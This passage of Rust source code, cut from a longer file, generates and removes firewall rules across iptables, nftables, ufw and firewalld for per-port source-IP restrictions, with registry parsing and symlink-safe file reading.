        ssh_ports.sort_unstable();
        ssh_ports.dedup();
        let mut ports: Vec<u16> = proxy_ports.to_vec();
        ports.sort_unstable();
        ports.dedup();
        let mut sources: Vec<String> = Vec::new();
        for s in allowed_sources {
            let s = canonical_source(s)?;
            if !sources.contains(&s) {
                sources.push(s);
            }
        }
        Ok(Self {
            port_sources: ports.iter().map(|p| (*p, sources.clone())).collect(),
            proxy_ports: ports,
            allowed_sources: sources,
            ssh_ports,
        })
    }
    /// Build from a per-port map (registry merge / remove-restore).
    pub fn from_port_sources(
        map: &std::collections::BTreeMap<u16, Vec<String>>,
        ssh_ports: &[u16],
    ) -> io::Result<Self> {
        if ssh_ports.is_empty() || ssh_ports.contains(&0) || map.contains_key(&0) {
            return Err(io::Error::new(io::ErrorKind::InvalidInput, "port 0"));
        }
        let mut ssh_ports: Vec<u16> = ssh_ports.to_vec();
        ssh_ports.sort_unstable();
        ssh_ports.dedup();
        let mut port_sources = Vec::new();
        let mut union: Vec<String> = Vec::new();
        for (port, sources) in map {
            let mut dedup: Vec<String> = Vec::new();
            for s in sources {
                let s = canonical_source(s)?;
                if !dedup.contains(&s) {
                    dedup.push(s.clone());
                }
                if !union.contains(&s) {
                    union.push(s);
                }
            }
            port_sources.push((*port, dedup));
        }
        Ok(Self {
            proxy_ports: map.keys().copied().collect(),
            allowed_sources: union,
            port_sources,
            ssh_ports,
        })
    }
    pub fn sources_for(&self, port: u16) -> &[String] {
        self.port_sources
            .iter()
            .find(|(p, _)| *p == port)
            .map(|(_, s)| s.as_slice())
            .unwrap_or(&[])
    }
    fn v6_sources(&self) -> Vec<&str> {
        self.allowed_sources
            .iter()
            .filter(|s| s.contains(':'))
            .map(String::as_str)
            .collect()
    }
    fn restricted(&self) -> bool {
        self.port_sources.iter().any(|(_, s)| !s.is_empty())
    }
    fn restricted_ports(&self) -> Vec<u16> {
        self.port_sources
            .iter()
            .filter(|(_, s)| !s.is_empty())
            .map(|(p, _)| *p)
            .collect()
    }
}

fn validate_source(s: &str) -> io::Result<()> {
    let bad = || io::Error::new(io::ErrorKind::InvalidInput, format!("bad source {s}"));
    let (addr, prefix) = match s.split_once('/') {
        Some((a, p)) => {
            // sweep-v210 A9: u8::from_str accepts "+24", and
            // "024" parses too -- neither spelling is one the
            // backends echo back, so registry string identity
            // and rule identity diverged (a "+24" allow could
            // never be matched for deletion). Canonical
            // decimal only: digits, no sign, no leading zero
            // unless the value is exactly 0.
            if p.is_empty()
                || !p.bytes().all(|b| b.is_ascii_digit())
                || (p.len() > 1 && p.starts_with('0'))
            {
                return Err(bad());
            }
            (a, Some(p.parse::<u8>().map_err(|_| bad())?))
        }
        None => (s, None),
    };
    let ip: IpAddr = addr.parse().map_err(|_| bad())?;
    let max = if ip.is_ipv4() { 32 } else { 128 };
    if prefix.is_some_and(|p| p > max) {
        return Err(bad());
    }
    Ok(())
}

/// Canonical spelling of a validated source: host bits masked
/// off (1.2.3.4/24 -> 1.2.3.0/24) and the address in std
/// Display form. Backends mask host bits themselves (or, nft,
/// reject them), and the registry compares sources as
/// strings: without canonicalisation the same network under
/// two spellings installed twice and revoked once, leaving
/// the other allow standing (sweep-v210 A9).
fn canonical_source(s: &str) -> io::Result<String> {
    validate_source(s)?;
    let (addr, prefix) = match s.split_once('/') {
        Some((a, p)) => (a, Some(p.parse::<u8>().unwrap_or(0))),
        None => (s, None),
    };
    let ip: IpAddr = addr
        .parse()
        .map_err(|_| io::Error::new(io::ErrorKind::InvalidInput, format!("bad source {s}")))?;
    Ok(match (ip, prefix) {
        (IpAddr::V4(v4), Some(p)) => {
            let mask: u32 = if p == 0 { 0 } else { u32::MAX << (32 - p) };
            format!("{}/{p}", std::net::Ipv4Addr::from(u32::from(v4) & mask))
        }
        (IpAddr::V6(v6), Some(p)) => {
            let mask: u128 = if p == 0 { 0 } else { u128::MAX << (128 - p) };
            format!("{}/{p}", std::net::Ipv6Addr::from(u128::from(v6) & mask))
        }
        (ip, None) => ip.to_string(),
    })
}

#[derive(Clone, Debug)]
pub struct FwStep {
    pub argv: Vec<String>,
    pub stdin: Option<String>,
    /// Failure is acceptable (e.g. deleting a rule that is absent).
    pub tolerate_failure: bool,
    /// With tolerate_failure: only "does not exist" failures are
    /// tolerated; anything else (permission, syntax, backend down)
    /// is a real error so removal cannot silently leave orphans.
    pub tolerate_not_exist_only: bool,
    /// With tolerate_failure: only "already enabled" failures are
    /// tolerated (firewalld duplicate rich rule); real errors
    /// (invalid rule, backend down) must surface, not be swallowed.
    pub tolerate_already_enabled_only: bool,
    /// If this check argv exits 0, skip the main argv (ensure-jump).
    pub check_argv: Option<Vec<String>>,
    /// Skip when `<bin> -S INPUT` shows `-j ABOX` as the FIRST
    /// INPUT rule (N-02: existence anywhere is not enough -- an
    /// allowPort ACCEPT head-inserted before the jump bypassed
    /// the whole ABOX chain).
    pub check_first_jump: Option<String>,
    /// b20 iptables: argv is the `<bin> -S INPUT` probe; running
    /// the step deletes every stale `-j ABOX` jump below rule 1
    /// by number (insert-first ordering means INPUT is never
    /// left without the jump). None for ordinary steps.
    pub prune_stale_jumps: Option<String>,
    /// v211 iptables residue: argv is the `<bin> -S INPUT`
    /// probe; running the step deletes EVERY `-j ABOX` jump
    /// (a single `-D INPUT -j ABOX` left duplicate jumps
    /// behind, which then kept the chain undeletable).
    pub remove_all_jumps: Option<String>,
    /// b20 ufw: argv is the `ufw status numbered` probe; running
    /// the step deletes the numbered copies of this SSH port's
    /// allow carrying exactly this comment. Used to retire the
    /// old SSH copy only after its replacement is prepended, so
    /// an SSH allow exists at every instant.
    pub ufw_delete_ssh_comment: Option<(u16, String)>,
    /// Journal encoding override for steps whose argv alone
    /// does not describe them (SSH-allow revoke): the pending
    /// row stores this argv instead, and pending_steps
    /// expands it back into the real step(s).
    pub journal_as: Option<Vec<String>>,
}

impl FwStep {
    fn new(argv: &[&str]) -> Self {
        Self {
            argv: argv.iter().map(|s| s.to_string()).collect(),
            stdin: None,
            tolerate_failure: false,
            tolerate_not_exist_only: false,
            tolerate_already_enabled_only: false,
            check_argv: None,
            check_first_jump: None,
            prune_stale_jumps: None,
            remove_all_jumps: None,
            ufw_delete_ssh_comment: None,
            journal_as: None,
        }
    }
    fn tolerated_already_enabled(mut self) -> Self {
        self.tolerate_failure = true;
        self.tolerate_already_enabled_only = true;
        self
    }
    /// Removal steps: tolerate only already-absent rule/chain/table.
    fn tolerated_not_exist(mut self) -> Self {
        self.tolerate_failure = true;
        self.tolerate_not_exist_only = true;
        self
    }
}

#[derive(Clone, Debug)]
pub struct FwPlan {
    pub backend: FwBackend,
    /// (rel path under root, content) persisted via tx before live exec.
    pub files: Vec<(String, String)>,
    pub steps: Vec<FwStep>,
}

pub const REGISTRY_REL: &str = "etc/ddr/.firewall-native.rules";

fn registry_text_rows(
    backend: FwBackend,
    spec: &FwSpec,
    allow_rows: &[String],
    other_rows: &[String],
) -> String {
    let mut out = format!("# backend={}\n", backend.name());
    // DS2 suspicion 3: persist the SSH ports this apply
    // installed allows for, so a later apply with a changed
    // SSH port can revoke the old allow instead of leaving
    // it standing forever (registry previously recorded no
    // SSH state at all).
    out.push_str(&format!(
        "# ssh-ports={}\n",
        spec.ssh_ports
            .iter()
            .map(u16::to_string)
            .collect::<Vec<_>>()
            .join(",")
    ));
    for (p, sources) in &spec.port_sources {
        for proto in ["tcp", "udp"] {
            for s in sources {
                out.push_str(&format!(
                    "specified-ip|{}|{p}|{proto}|{s}\n",
                    backend.name()
                ));
            }
        }
    }
    for row in allow_rows.iter().chain(other_rows.iter()) {
        out.push_str(row);
        out.push('\n');
    }
    out
}

/// Parsed firewall registry (N-02): per-port specified-IP sources
/// plus preserved allowPort / unknown rows. The registry is the
/// ownership truth for apply-merge and remove-restore; a caller
/// spec alone never proves what is actually enforced.
#[derive(Default)]
struct Registry {
    backend: Option<FwBackend>,
    ssh_ports: Vec<u16>,
    port_sources: std::collections::BTreeMap<u16, Vec<String>>,
    allow_rows: Vec<String>,
    other_rows: Vec<String>,
}

fn parse_registry(text: &str) -> Registry {
    let mut reg = Registry::default();
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        if let Some(name) = line.strip_prefix("# backend=") {
            reg.backend = FwBackend::parse(name);
            continue;
        }
        if let Some(list) = line.strip_prefix("# ssh-ports=") {
            reg.ssh_ports = list
                .split(',')
                .filter_map(|s| s.trim().parse::<u16>().ok())
                .filter(|p| *p > 0)
                .collect();
            continue;
        }
        let parts: Vec<&str> = line.split('|').collect();
        if parts.len() == 5 && parts[0] == "specified-ip" {
            if reg.backend.is_none() {
                reg.backend = FwBackend::parse(parts[1]);
            }
            if let Ok(port) = parts[2].parse::<u16>() {
                if port > 0 && validate_source(parts[4]).is_ok() {
                    let entry = reg.port_sources.entry(port).or_default();
                    if !entry.iter().any(|x| x == parts[4]) {
                        entry.push(parts[4].to_string());
                    }
                    continue;
                }
            }
            reg.other_rows.push(line.to_string());
        } else if parts.first() == Some(&"allow") {
            if !reg.allow_rows.iter().any(|r| r == line) {
                reg.allow_rows.push(line.to_string());
            }
        } else if !line.starts_with('#') {
            reg.other_rows.push(line.to_string());
        }
    }
    reg
}

/// Read our own firewall registry under root, N31-hardened: a
/// symlinked `etc`/`etc/ddr` ancestor or a symlinked/non-regular
/// registry file is an error, never followed -- the registry is
/// A-Box state (0600 regular file), and allow_ports_live rewrites
/// it preserving rows, so following a planted link would read
/// (and then bless) foreign content. `Ok(None)` = absent.
/// Capped at 4 MiB like the other state files.
fn read_registry_text(root: &Path) -> io::Result<Option<String>> {
    read_text_under_root_nofollow(root, REGISTRY_REL, 4 << 20)
}

/// Generic form of the registry read for other A-Box-owned text
/// under root (unit files): every ancestor component of `rel`
/// must be a real directory, the final file a regular
/// non-symlink (O_NOFOLLOW handle check), size capped.
fn read_text_under_root_nofollow(root: &Path, rel: &str, cap: u64) -> io::Result<Option<String>> {
    use std::os::unix::fs::OpenOptionsExt;
    let mut dir = root.to_path_buf();
    let ancestors: Vec<&str> = rel.split('/').collect();
    for comp in &ancestors[..ancestors.len().saturating_sub(1)] {
        dir.push(comp);
        match std::fs::symlink_metadata(&dir) {
            Ok(m) if m.is_dir() && !m.file_type().is_symlink() => {}
            Ok(_) => {
                return Err(io::Error::new(
                    io::ErrorKind::InvalidData,
                    format!("dir chain symlinked/not a directory: {}", dir.display()),
                ))
            }
            Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(None),
            Err(e) => return Err(e),
        }
    }
    let path = root.join(rel);
    let mut f = match std::fs::OpenOptions::new()
        .read(true)
        // O_NONBLOCK: a FIFO planted at the final path would
        // otherwise block the read-only open forever, before the
        // is_file() check below can refuse it (shard-72). It does
        // not affect reads from a regular file.
        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC | libc::O_NONBLOCK)
        .open(&path)
    {
        Ok(f) => f,
        Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(e),
    };
    if !f.metadata()?.is_file() {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("{} is not a regular file (symlink refused)", path.display()),
        ));
    }
    let mut buf = Vec::new();
    Read::by_ref(&mut f).take(cap + 1).read_to_end(&mut buf)?;
    if buf.len() as u64 > cap {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("{} too large", path.display()),
        ));
    }
    // sweep-v210 A7: strict UTF-8. Lossy conversion invented
    // U+FFFD in registry/unit rows, which the next rewrite
    // then persisted -- silent corruption of foreign rows
    // and a source spelling that no longer matched the live
    // rule. Non-UTF8 state is an error, never a rewrite.
    String::from_utf8(buf).map(Some).map_err(|e| {
        io::Error::new(
            io::ErrorKind::InvalidData,
            format!("{} is not valid UTF-8: {e}", path.display()),
        )
    })
}

/// Backend recorded by a previous apply, if any (for remove).
/// A symlinked registry reads as no registry (fail-closed: the
/// caller then cannot prove which backend to remove).
pub fn registry_backend(root: &Path) -> Option<FwBackend> {
    let text = read_registry_text(root).ok().flatten()?;
    for line in text.lines() {
        if let Some(name) = line.strip_prefix("# backend=") {
            return FwBackend::parse(name);
        }
        // Tolerate header-less registries: specified-ip|<backend>|...
        let mut parts = line.split('|');
        if parts.next() == Some("specified-ip") {
            if let Some(b) = parts.next().and_then(FwBackend::parse) {
                return Some(b);
            }
        }
    }
    None
}

pub fn generate(backend: FwBackend, spec: &FwSpec) -> FwPlan {
    match backend {
        FwBackend::Iptables(_) => gen_iptables(backend, spec),
        FwBackend::Nftables => gen_nftables(spec),
        FwBackend::Ufw => gen_ufw(spec),
        FwBackend::Firewalld => gen_firewalld(spec),
    }
}

fn iptables_restore_text(spec: &FwSpec, v6: bool) -> String {
    // Dedicated ABOX chain, flushed on each restore: re-apply is
    // idempotent and never touches the user's own INPUT rules.
    // Per-port sources (N-02); a restricted port drops in BOTH
    // families even when its sources are single-family.
    let mut out = String::from("*filter\n:ABOX - [0:0]\n-F ABOX\n");
    for p in &spec.ssh_ports {
        out.push_str(&format!("-A ABOX -p tcp --dport {p} -j ACCEPT\n"));
    }
    for (p, sources) in &spec.port_sources {
        for s in sources.iter().filter(|s| s.contains(':') == v6) {
            out.push_str(&format!("-A ABOX -p tcp -s {s} --dport {p} -j ACCEPT\n"));
            out.push_str(&format!("-A ABOX -p udp -s {s} --dport {p} -j ACCEPT\n"));
        }
        if !sources.is_empty() {
            out.push_str(&format!("-A ABOX -p tcp --dport {p} -j DROP\n"));
            out.push_str(&format!("-A ABOX -p udp --dport {p} -j DROP\n"));
        }
    }
    out.push_str("-A ABOX -j RETURN\nCOMMIT\n");
    out
}

/// Insert-first ABOX jump re-assertion (N-02 + b20): the
/// insert skips only when `-S INPUT` proves the jump is already
/// first (mere existence let an allowPort ACCEPT sit in front
/// and bypass the chain); the prune step then deletes any
/// stale jumps below rule 1 by number, so INPUT is never left
/// without a jump and duplicate jumps do not accumulate.
fn abox_jump_steps(bin: &str) -> Vec<FwStep> {
    let mut ins = FwStep::new(&[bin, "-I", "INPUT", "1", "-j", "ABOX"]);
    ins.check_first_jump = Some(bin.to_string());
    let mut prune = FwStep::new(&[bin, "-S", "INPUT"]);
    prune.prune_stale_jumps = Some(bin.to_string());
    vec![ins, prune]
}

/// Delete stale `-j ABOX` jumps below INPUT rule 1 by rule
/// number (descending, so numbers stay valid). Never
/// `-D INPUT -j ABOX`: that would delete the first (live)
/// jump. A parseable snapshot whose first rule is not the
/// jump is an error -- the insert step should have put it
/// there, and proceeding would bless an exposed INPUT. An
/// empty/unparseable snapshot (RecordExecutor canned-empty)
/// proves nothing and prunes nothing.
/// Delete every `-j ABOX` jump from INPUT by number
/// (descending). Absent chain/table reads as no jumps.
/// S2-1: any INPUT rule jumping to ABOX, including match/
/// comment-carrying forms (`-A INPUT -m comment ... -j ABOX`)
/// an older/foreign install may have left. Exact-shape-only
/// matching left those behind and `-X ABOX` then failed.
fn is_abox_jump(rule: &str) -> bool {
    let toks: Vec<&str> = rule.split_whitespace().collect();
    toks.windows(2).any(|w| w == ["-j", "ABOX"])
        || toks.iter().any(|t| *t == "--jump=ABOX" || *t == "-jABOX")
}

fn remove_all_abox_jumps(exec: &mut dyn Executor, bin: &str) -> io::Result<()> {
    let (ok, out) = exec.run_status(&[bin, "-S", "INPUT"], b"")?;
    if !ok {
        // No table/chain yet: nothing to remove. Other errors
        // surface via the -F/-X steps that follow.
        return Ok(());
    }
    let nums: Vec<usize> = out
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with("-A INPUT"))
        .enumerate()
        .filter(|(_, l)| is_abox_jump(l))
        .map(|(i, _)| i + 1)
        .collect();
    for num in nums.iter().rev() {
        exec.run(&[bin, "-D", "INPUT", &num.to_string()])?;
    }
    Ok(())
}

fn prune_stale_abox_jumps(exec: &mut dyn Executor, bin: &str) -> io::Result<()> {
    let (ok, out) = exec.run_status(&[bin, "-S", "INPUT"], b"")?;
    if !ok {
        return Err(io::Error::other(format!(
            "{bin} -S INPUT failed ({out}); cannot prune stale ABOX jumps"
        )));
    }
    let rules: Vec<&str> = out
        .lines()
        .filter(|l| l.starts_with("-A INPUT"))
        .map(str::trim)
        .collect();
    if rules.is_empty() && !out.lines().any(|l| l.starts_with("-P INPUT")) {
        return Ok(());
    }
    if rules.first() != Some(&"-A INPUT -j ABOX") {
        return Err(io::Error::other(format!(
            "{bin}: ABOX jump is not first in INPUT after insert; refusing to prune"
        )));
    }
    let stale: Vec<usize> = rules
        .iter()
        .enumerate()
        .filter(|(i, l)| *i > 0 && is_abox_jump(l))
        .map(|(i, _)| i + 1)
        .collect();
    for num in stale.iter().rev() {
        exec.run(&[bin, "-D", "INPUT", &num.to_string()])?;
    }
    Ok(())
}

/// Numbered ufw rules for one SSH port carrying exactly
/// `comment` (v4 and v6 entries are separate numbers).
fn ufw_numbered_ssh_rules(out: &str, port: u16, comment: &str) -> Vec<usize> {
    // sweep-v210 A5: exact generated shape only. The old
    // matcher (first field + ALLOW substring + comment)
    // deleted same-shape foreign rules: a source-restricted
    // `22/tcp ALLOW IN 1.2.3.4 # abox-ssh`, an OUT/FWD rule,
    // or an interface-bound `22/tcp on eth0 ALLOW IN
    // Anywhere # abox-ssh` all matched and were retired by
    // number. Only `[n] <port>/tcp [(v6)] ALLOW IN Anywhere
    // [(v6)] # <comment>` -- the shape gen_ufw installs --
    // may be deleted.
    let want = format!("{port}/tcp");
    out.lines()
        .filter_map(|line| {
            let line = line.trim_start();
            let (num, rest) = line.strip_prefix('[')?.split_once(']')?;
            let num: usize = num.trim().parse().ok()?;
            let (rule, rule_comment) = rest.rsplit_once('#')?;
            if rule_comment.trim() != comment {
                return None;
            }
            let fields: Vec<&str> = rule.split_whitespace().collect();
            let shape_ok = match fields.as_slice() {
                [to, "ALLOW", "IN", "Anywhere"] => *to == want,
                [to, "(v6)", "ALLOW", "IN", "Anywhere", "(v6)"] => *to == want,
                _ => false,
            };
            shape_ok.then_some(num)
        })
        .collect()
}

/// Delete one comment's numbered SSH-allow copies (descending).
/// Only ever called while another SSH allow copy is known to
/// exist (b20), so SSH is never left without an allow. A
/// status failure is loud for the same reason: the surviving
/// copy keeps SSH reachable while the operator retries.
fn ufw_delete_ssh_comment(exec: &mut dyn Executor, port: u16, comment: &str) -> io::Result<()> {
    let (ok, out) = exec.run_status(&["ufw", "status", "numbered"], b"")?;
    if !ok {
        return Err(io::Error::other(format!(
            "ufw status numbered failed ({out}); SSH allow copies left in place"
        )));
    }
    for num in ufw_numbered_ssh_rules(&out, port, comment).iter().rev() {
        exec.run(&["ufw", "--force", "delete", &num.to_string()])?;
    }
    Ok(())
}

fn gen_iptables(backend: FwBackend, spec: &FwSpec) -> FwPlan {
    let (v4bin, v6bin, v4restore, v6restore) = backend.iptables_bins();
    let files = vec![
        (
            "etc/ddr/iptables.v4".to_string(),
            iptables_restore_text(spec, false),
        ),
        (
            "etc/ddr/iptables.v6".to_string(),
            iptables_restore_text(spec, true),
        ),
    ];
    // Jump position re-asserted on EVERY apply (N-02), b20
    // ordering: insert the new jump at INPUT 1 FIRST, then
    // delete stale jumps below it by number. The old
    // delete-then-insert left INPUT with no ABOX jump between
    // the two steps (and permanently if the insert failed).
    let jump_steps = abox_jump_steps;
    let mut steps = vec![
        FwStep::new(&[v4restore, "--noflush", "/etc/ddr/iptables.v4"]),
        FwStep::new(&[v6restore, "--noflush", "/etc/ddr/iptables.v6"]),
    ];
    steps.extend(jump_steps(v4bin));
    steps.extend(jump_steps(v6bin));
    FwPlan {
        backend,
        files,
        steps,
    }
}

fn gen_nftables(spec: &FwSpec) -> FwPlan {
    let mut body = String::from(
        "# A-Box specified-IP (nftables). add+flush makes re-apply idempotent.\n\
         add table inet abox\nflush table inet abox\n\
         table inet abox {\n    chain input {\n        \
         type filter hook input priority -10; policy accept;\n",
    );
    for p in &spec.ssh_ports {
        body.push_str(&format!(
            "        tcp dport {p} accept comment \"abox-ssh\"\n"
        ));
    }
    let restricted = spec.restricted_ports();
    if !restricted.is_empty() {
        // Group ports by identical per-family source set (N-02):
        // uniform specs keep the single-set shape, mixed per-port
        // lists get one accept pair per group.
        for (family, v6) in [("ip", false), ("ip6", true)] {
            let mut groups: Vec<(Vec<String>, Vec<u16>)> = Vec::new();
            for (port, sources) in &spec.port_sources {
                let fam: Vec<String> = sources
                    .iter()
                    .filter(|x| x.contains(':') == v6)
                    .cloned()
                    .collect();
                if fam.is_empty() {
                    continue;
                }
                if let Some((_, ports)) = groups.iter_mut().find(|(srcs, _)| *srcs == fam) {
                    ports.push(*port);
                } else {
                    groups.push((fam, vec![*port]));
                }
            }
            for (sources, ports) in groups {
                let set = sources.join(", ");
                let ports = ports
                    .iter()
                    .map(u16::to_string)
                    .collect::<Vec<_>>()
                    .join(", ");
                body.push_str(&format!(
                    "        {family} saddr {{ {set} }} tcp dport {{ {ports} }} accept\n"
                ));
                body.push_str(&format!(
                    "        {family} saddr {{ {set} }} udp dport {{ {ports} }} accept\n"
                ));
            }
        }
        let ports = restricted
            .iter()
            .map(u16::to_string)
            .collect::<Vec<_>>()
            .join(", ");
        body.push_str(&format!("        tcp dport {{ {ports} }} drop\n"));
        body.push_str(&format!("        udp dport {{ {ports} }} drop\n"));
    }
    body.push_str("    }\n}\n");
    FwPlan {
        backend: FwBackend::Nftables,
        files: vec![("etc/ddr/fw/abox.nft".to_string(), body)],
        steps: vec![FwStep::new(&["nft", "-f", "/etc/ddr/fw/abox.nft"])],
    }
}

/// UFW rules in FINAL order (SSH, allows, denies), without the
/// `prepend` verb.
fn ufw_final_cmds(spec: &FwSpec) -> Vec<Vec<String>> {
    let mut cmds: Vec<Vec<String>> = spec
        .ssh_ports
        .iter()
        .map(|p| {
            vec![
                "ufw".into(),
                "allow".into(),
                format!("{p}/tcp"),
                "comment".into(),
                "abox-ssh".into(),
            ]
        })
        .collect();
    if spec.restricted() {
        for (p, sources) in &spec.port_sources {
            for proto in ["tcp", "udp"] {
                for s in sources {
                    cmds.push(vec![
                        "ufw".into(),
                        "allow".into(),
                        "proto".into(),
                        proto.into(),
                        "from".into(),
                        s.clone(),
                        "to".into(),
                        "any".into(),
                        "port".into(),
                        p.to_string(),
                        "comment".into(),
                        format!("abox-{p}-{proto}"),
                    ]);
                }
            }
        }
        // Deny AFTER allows: ufw is first-match. Restricted
        // ports only (per-port sources, N-02).
        for p in spec.restricted_ports() {
            let p = &p;
            for proto in ["tcp", "udp"] {
                cmds.push(vec![
                    "ufw".into(),
                    "deny".into(),
                    "proto".into(),
                    proto.into(),
                    "from".into(),
                    "any".into(),
                    "to".into(),
                    "any".into(),
                    "port".into(),
                    p.to_string(),
                    "comment".into(),
                    format!("abox-deny-{p}-{proto}"),
                ]);
            }
        }
    }
    cmds
}

fn gen_ufw(spec: &FwSpec) -> FwPlan {
    let final_cmds = ufw_final_cmds(spec);
    let prepend = |c: &[String]| -> Vec<String> {
        let mut v = c.to_vec();
        v.insert(1, "prepend".into());
        v
    };
    let mut text = String::from(
        "# A-Box specified-IP: ufw final rule order (SSH first); applied with prepend.\n",
    );
    for c in &final_cmds {
        text.push_str(&prepend(c).join(" "));
        text.push('\n');
    }
    // ufw is first-match and plain `allow` APPENDS: a pre-existing
    // deny would shadow our allows, so rules are prepended ahead
    // of existing ones. `insert 1` is NOT equivalent: S1 dry-run
    // (N21) proved it fails on an empty rule set and for v6 rules,
    // while `prepend` works in both.
    //
    // Execution order (shard-72 + b20): the SSH allow is
    // prepended FIRST so a mid-apply failure never leaves a
    // fresh deny ahead of a missing SSH accept; allows/denies
    // then prepend in reverse (final allows-then-denies), which
    // pushes SSH last. Restoring SSH-first must never pass
    // through zero SSH allows: the old delete-then-re-prepend
    // locked SSH out if the re-prepend (or the process) died
    // between the two. Per port instead: retire any stale
    // `abox-ssh-final` copies by number (the `abox-ssh` copy
    // still exists), prepend a fresh `abox-ssh-final` copy at
    // the top (a distinct comment, so ufw does not skip it as
    // an existing rule), then retire the `abox-ssh` copies by
    // number. An SSH allow exists at every instant, and only
    // our own commented copies are ever deleted -- an admin's
    // pre-existing allow is untouched.
    let ssh_count = spec.ssh_ports.len();
    let step_of = |c: &[String]| FwStep::new(&c.iter().map(String::as_str).collect::<Vec<_>>());
    let mut steps: Vec<FwStep> = Vec::new();
    for c in &final_cmds[..ssh_count] {
        steps.push(step_of(&prepend(c)));
    }
    if final_cmds.len() > ssh_count {
        for c in final_cmds[ssh_count..].iter().rev() {
            steps.push(step_of(&prepend(c)));
        }
        for p in &spec.ssh_ports {
            let mut retire_final = FwStep::new(&["ufw", "status", "numbered"]);
            retire_final.ufw_delete_ssh_comment = Some((*p, "abox-ssh-final".into()));
            steps.push(retire_final);
            steps.push(step_of(&prepend(&[
                "ufw".into(),
                "allow".into(),
                format!("{p}/tcp"),
                "comment".into(),
                "abox-ssh-final".into(),
            ])));
            let mut retire_plain = FwStep::new(&["ufw", "status", "numbered"]);
            retire_plain.ufw_delete_ssh_comment = Some((*p, "abox-ssh".into()));
            steps.push(retire_plain);
        }
    }
    FwPlan {
        backend: FwBackend::Ufw,
        files: vec![("etc/ddr/fw/ufw.rules".to_string(), text)],
        steps,
    }
}

fn firewalld_rich_rules(spec: &FwSpec) -> Vec<String> {
    firewalld_rich_rules_prio(spec, "-40")
}

/// Rich rules with a chosen drop priority. Current shape: SSH
/// -100, source accept -50, drop -40. The drop MUST be negative
/// (N-02): firewalld evaluates negative-priority rich rules
/// before other primitives (the deploy-time --add-port accept)
/// and positive ones after, so the old drop=+100 sat behind
/// add-port and specified-IP was bypassed on every normal deploy.
/// "-100" variant exists only to revoke legacy rules.
fn firewalld_rich_rules_prio(spec: &FwSpec, drop_prio: &str) -> Vec<String> {
    let mut rules = Vec::new();
    for family in ["ipv4", "ipv6"] {
        for p in &spec.ssh_ports {
            rules.push(format!(
                "rule priority=\"-100\" family=\"{family}\" port port=\"{p}\" protocol=\"tcp\" accept"
            ));
        }
    }
    for (p, sources) in &spec.port_sources {
        for s in sources {
            let family = if s.contains(':') { "ipv6" } else { "ipv4" };
            for proto in ["tcp", "udp"] {
                rules.push(format!(
                    "rule priority=\"-50\" family=\"{family}\" source address=\"{s}\" \
                     port port=\"{p}\" protocol=\"{proto}\" accept"
                ));
            }
        }
        if !sources.is_empty() {
            for family in ["ipv4", "ipv6"] {
                for proto in ["tcp", "udp"] {
                    rules.push(format!(
                        "rule priority=\"{drop_prio}\" family=\"{family}\" \
                         port port=\"{p}\" protocol=\"{proto}\" drop"
                    ));
                }
            }
        }
    }
    rules
}

/// Revocation steps for legacy firewalld drop rules (priority
/// 100, pre-N-02) for the given ports.
fn firewalld_legacy_drop_removes(spec: &FwSpec) -> Vec<FwStep> {
    let mut steps = Vec::new();
    for r in firewalld_rich_rules_prio(spec, "100") {
        if !r.contains(" drop") {
            continue;
        }
        steps.push(
            FwStep::new(&["firewall-cmd", &format!("--remove-rich-rule={r}")])
                .tolerated_not_exist(),
        );
        steps.push(
            FwStep::new(&[
                "firewall-cmd",
                "--permanent",
                &format!("--remove-rich-rule={r}"),
            ])
            .tolerated_not_exist(),
        );
    }
    steps
}

fn gen_firewalld(spec: &FwSpec) -> FwPlan {
    let rules = firewalld_rich_rules(spec);
    let mut text = String::from("# A-Box specified-IP: firewalld rich rules (default zone).\n");
    let mut steps = Vec::new();
    for r in &rules {
        text.push_str(r);
        text.push('\n');
        // Runtime + permanent, no --reload (reload would drop other
        // runtime-only state). Only ALREADY_ENABLED (duplicate rich
        // rule) is tolerated; any other firewall-cmd failure is a
        // real error and must not be swallowed.
        steps.push(
            FwStep::new(&["firewall-cmd", &format!("--add-rich-rule={r}")])
                .tolerated_already_enabled(),
        );
        steps.push(
            FwStep::new(&[
                "firewall-cmd",
                "--permanent",
                &format!("--add-rich-rule={r}"),
            ])
            .tolerated_already_enabled(),
        );
    }
    FwPlan {
        backend: FwBackend::Firewalld,
        files: vec![("etc/ddr/fw/firewalld.richrules".to_string(), text)],
        steps,
    }
}

/// Live removal steps. SSH allow is deliberately KEPT for ufw/
/// firewalld (it may pre-date us; removing it risks lockout).
/// iptables/nft remove only our own chain/table.
pub fn generate_remove(backend: FwBackend, spec: &FwSpec) -> Vec<FwStep> {
    match backend {
        FwBackend::Iptables(_) => {
            let (v4bin, v6bin, _, _) = backend.iptables_bins();
            let mut steps = Vec::new();
            for bin in [v4bin, v6bin] {
                let mut del = FwStep::new(&[bin, "-S", "INPUT"]);
                del.remove_all_jumps = Some(bin.to_string());
                steps.push(del);
                steps.push(FwStep::new(&[bin, "-F", "ABOX"]).tolerated_not_exist());
                steps.push(FwStep::new(&[bin, "-X", "ABOX"]).tolerated_not_exist());
            }
            steps
        }
        FwBackend::Nftables => {
            vec![FwStep::new(&["nft", "delete", "table", "inet", "abox"]).tolerated_not_exist()]
        }
        FwBackend::Ufw => {
            let mut steps = Vec::new();
            for (p, sources) in &spec.port_sources {
                for proto in ["tcp", "udp"] {
                    for s in sources {
                        // Two copies may exist (original +
                        // v230 C7 reassert); delete both.
                        for _ in 0..2 {
                            steps.push(
                                FwStep::new(&[
                                    "ufw",
                                    "--force",
                                    "delete",
                                    "allow",
                                    "proto",
                                    proto,
                                    "from",
                                    s,
                                    "to",
                                    "any",
                                    "port",
                                    &p.to_string(),
                                ])
                                .tolerated_not_exist(),
                            );
                        }
                    }
                    if sources.is_empty() {
                        continue;
                    }
                    steps.push(
                        FwStep::new(&[
                            "ufw",
                            "--force",
                            "delete",
                            "deny",
                            "proto",
                            proto,
                            "from",
                            "any",
                            "to",
                            "any",
                            "port",
                            &p.to_string(),
                        ])
                        .tolerated_not_exist(),
                    );
                }
            }
            steps
        }
        FwBackend::Firewalld => {
            let mut steps = Vec::new();
            for r in firewalld_rich_rules(spec) {
                if r.contains("priority=\"-100\"") {
